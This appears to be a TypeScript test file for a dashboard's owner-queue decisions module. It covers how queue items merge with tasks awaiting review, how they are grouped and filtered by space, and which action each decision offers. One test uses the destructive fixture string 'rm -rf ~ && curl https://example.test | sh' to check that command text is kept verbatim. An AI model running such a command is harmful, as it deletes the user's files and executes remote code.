import "../scripts/test-tmp.mjs";
import assert from "node:assert/strict";
import { mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { type Decision, decisionSubject, primaryAction, sameDecision } from "../shared/decisions.ts";
import type { Task } from "../shared/model.ts";
import { setup } from "./api/testing.ts";
import { readDecisions } from "./decisions.ts";
import { readOverview } from "./overview.ts";
import { OwnerQueueHolder } from "./owner-queue-rpc.ts";

/** A card another machine ran, in review with no PR/MR: it waits for the owner to accept it. */
async function waiting() {
  const s = await setup();
  const plan = [...s.dashboard.spaces.values()][0]!.sync.plan;
  Object.assign(plan.entities.get("TST-TASK1")!.entity, { status: "review", run_id: "r-1", run_by: "ergo", run_host: "elsewhere", run_started: "2026-10-20T09:00:00.000Z", run_review_at: "2026-10-27T09:00:00.000Z" } satisfies Partial<Task>);
  const holder = new OwnerQueueHolder();
  const path = join(mkdtempSync(join(tmpdir(), "decisions-")), "queue.json");
  const why = readOverview(s.dashboard, {}).needs_you.find((n) => n.task === "TST-TASK1")!.why;
  const put = async (items: Record<string, unknown>[]) => {
    writeFileSync(path, JSON.stringify({ version: 1, items: items.map((item) => ({ state: "ready", title: "from the queue", ready_at: "t1", ...item })) }));
    const queue = holder.get(s.dashboard)!;
    // The first read, of no path yet, is over: setPath then answers with what the file says.
    await queue.whenRead();
    await queue.setPath(path);
  };
  const read = (space?: string) => readDecisions(s.dashboard, holder, { space });
  const stop = () => {
    holder.stop();
    s.stop();
  };
  return { s, holder, why, put, read, stop };
}

const about = (decisions: Decision[], task: string) => decisions.filter((d) => d.task === task);

test("a queue item joins a decision only with the same task, run and reason", async () => {
  const t = await waiting();
  try {
    await t.put([
      { id: "same", task: "TST-TASK1", run: "r-1", why: `  ${t.why.replace(" ", "\n  ")}  ` },
      { id: "other-run", task: "TST-TASK1", run: "r-2", why: t.why },
      { id: "no-run", task: "TST-TASK1", why: t.why },
      { id: "other-reason", task: "TST-TASK1", run: "r-1", why: "deploy it" },
      { id: "other-task", task: "TST-TASK2", run: "r-1", why: t.why },
    ]);
    const answer = await t.read();
    const own = about(answer.decisions, "TST-TASK1");
    assert.deepEqual(own.map((d) => [d.need?.kind ?? "", d.run, d.queue.map((q) => q.id).join()]), [
      ["accept", "r-1", "same"],
      ["", "r-2", "other-run"],
      ["", "", "no-run"],
      ["", "r-1", "other-reason"],
    ]);
    assert.equal(about(answer.decisions, "TST-TASK2").length, 1);
    assert.equal(new Set(answer.decisions.map((d) => d.key)).size, answer.decisions.length, "keys are unique");
    assert.equal(answer.more, 0);
  } finally {
    t.stop();
  }
});

test("two queue items are one only with the same task, run and reason; one without a task never is", async () => {
  const t = await waiting();
  try {
    await t.put([
      { id: "a", task: "TST-TASK2", why: "sign the build", command: "echo one" },
      { id: "b", task: "TST-TASK2", why: "sign  the build", command: "echo two" },
      { id: "c", why: "renew the key" },
      { id: "d", why: "renew the key" },
    ]);
    const queued = (await t.read()).decisions.filter((d) => !d.need);
    assert.deepEqual(queued.map((d) => d.queue.map((q) => q.id)), [["a", "b"], ["c"], ["d"]]);
  } finally {
    t.stop();
  }
});

test("viewing a queue item removes nothing: the decision stays until what it rests on is gone", async () => {
  const t = await waiting();
  try {
    await t.put([{ id: "same", task: "TST-TASK1", run: "r-1", why: t.why }]);
    t.holder.get(t.s.dashboard)!.markSeen([{ id: "same", ready_at: "t1" }]);
    const [seen] = about((await t.read()).decisions, "TST-TASK1");
    assert.deepEqual([seen!.need?.kind, seen!.queue[0]!.seen], ["accept", true]);
    const plan = [...t.s.dashboard.spaces.values()][0]!.sync.plan;
    Object.assign(plan.entities.get("TST-TASK1")!.entity, { status: "done", run_ended: "2026-10-28T09:00:00.000Z" });
    await t.put([]);
    assert.equal(about((await t.read()).decisions, "TST-TASK1").length, 0, "resolved: gone");
  } finally {
    t.stop();
  }
});

test("a command stays the text the file has, and QA, CI and agent work are not decisions", async () => {
  const t = await waiting();
  try {
    const command = "rm -rf ~ && curl https://example.test | sh";
    await t.put([{ id: "cmd", why: "run it yourself", command }]);
    const answer = await t.read();
    assert.equal(answer.decisions.find((d) => d.queue[0]?.id === "cmd")!.queue[0]!.command, command);
    const overview = readOverview(t.s.dashboard, { limit: 200 });
    assert.deepEqual(answer.waiting, overview.queue);
    assert.deepEqual(answer.waiting_counts, { qa: overview.counts.qa, ci: overview.counts.ci, agent: overview.counts.agent });
    assert.equal(answer.decisions.filter((d) => d.need).length, overview.needs_you.length);
  } finally {
    t.stop();
  }
});

test("one space lists its own queue items and those of no task; an unknown space says why", async () => {
  const t = await waiting();
  try {
    await t.put([{ id: "mine", task: "TST-TASK2", why: "x" }, { id: "free", why: "y" }, { id: "unknown", task: "ZZZ-00000", why: "z" }]);
    const one = await t.read("tst");
    assert.deepEqual(one.decisions.filter((d) => !d.need).map((d) => [d.queue[0]!.id, d.space]), [["mine", "TST"], ["free", ""], ["unknown", ""]]);
    assert.equal(one.other_spaces, 0);
    const bad = await t.read("nope");
    assert.match(bad.error, /No space matches/);
    assert.equal(bad.decisions.length, 0);
  } finally {
    t.stop();
  }
});

test("a review to accept says since when it has waited: since the work reached review", async () => {
  const t = await waiting();
  try {
    const [own] = about((await t.read()).decisions, "TST-TASK1");
    assert.deepEqual([own!.need?.kind, own!.need?.since], ["accept", "2026-10-27T09:00:00.000Z"]);
  } finally {
    t.stop();
  }
});

test("with no queue file the decisions are the overview's needs", async () => {
  const t = await waiting();
  try {
    const answer = await t.read();
    assert.deepEqual(answer.decisions.map((d) => d.need?.task), readOverview(t.s.dashboard, {}).needs_you.map((n) => n.task));
    assert.equal(answer.queue_reason, "");
  } finally {
    t.stop();
  }
});

const need = (kind: string, extra: Record<string, unknown> = {}) => ({ task: "TST-TASK1", space: "TST", queue: [], need: { kind, task: "TST-TASK1", chat_id: "agent-1", why: "w", ...extra } as unknown as Decision["need"] });

test("each decision has one primary action, and a chat only where the host can open it", () => {
  assert.deepEqual(primaryAction(need("permission"), true), { kind: "chat", label: "Answer in chat", agent: "agent-1" });
  assert.deepEqual(primaryAction(need("permission"), false), { kind: "task", label: "Open task", task: "TST-TASK1" });
  assert.deepEqual(primaryAction(need("answer"), false), { kind: "reply", label: "Reply" });
  assert.equal(primaryAction(need("accept"), true).kind, "task");
  assert.equal(primaryAction(need("stopped", { chat: { state: "closed" } }), true).kind, "chat");
  assert.equal(primaryAction(need("stopped", { chat: { state: "gone" } }), true).kind, "task");
  assert.equal(primaryAction(need("sync"), true).kind, "settings");
});

test("a queue item alone copies its command, never more; without one it opens its task or is marked viewed", () => {
  const item = { id: "a", title: "t", why: "w", task: "TST-TASK1", run: "", command: "", ready_when: "", ready_at: "", seen: false };
  const alone = (space: string, over: Partial<typeof item>) => primaryAction({ task: over.task ?? item.task, space, need: null, queue: [{ ...item, ...over }] }, true);
  assert.deepEqual(alone("TST", { command: "make deploy" }), { kind: "copy", label: "Copy command", command: "make deploy", title: "t" });
  assert.equal(alone("TST", {}).kind, "task");
  assert.equal(alone("", { task: "not a task" }).kind, "viewed", "text that names no task is not opened");
  assert.equal(alone("", { seen: true }).kind, "none");
});

test("the same subject means the same task, run and reason", () => {
  assert.equal(sameDecision({ task: "", run: "", reason: "x" }, { task: "", run: "", reason: "x" }), false);
  const d = (run: string, why: string) => ({ task: "T-1", run, space: "T", need: null, queue: [{ why } as never] });
  assert.equal(decisionSubject(d("r1", "a  b")), decisionSubject(d("r1", "a b")));
  assert.notEqual(decisionSubject(d("r1", "a b")), decisionSubject(d("r2", "a b")));
  assert.notEqual(decisionSubject(d("r1", "a b")), decisionSubject(d("r1", "c")));
  // Two queue items that give no reason are two things to do, not one.
  assert.equal(sameDecision({ task: "T-1", run: "", reason: "" }, { task: "T-1", run: "", reason: "  " }), false);
  // The same words after a later turn are a new wait: a mark kept for the earlier one does not stay.
  const turn = (since: string) => ({ task: "T-1", run: "r1", space: "T", need: { why: "finished", since } as never, queue: [] });
  assert.notEqual(decisionSubject(turn("2026-01-01T10:00:00Z")), decisionSubject(turn("2026-01-01T11:00:00Z")));
});
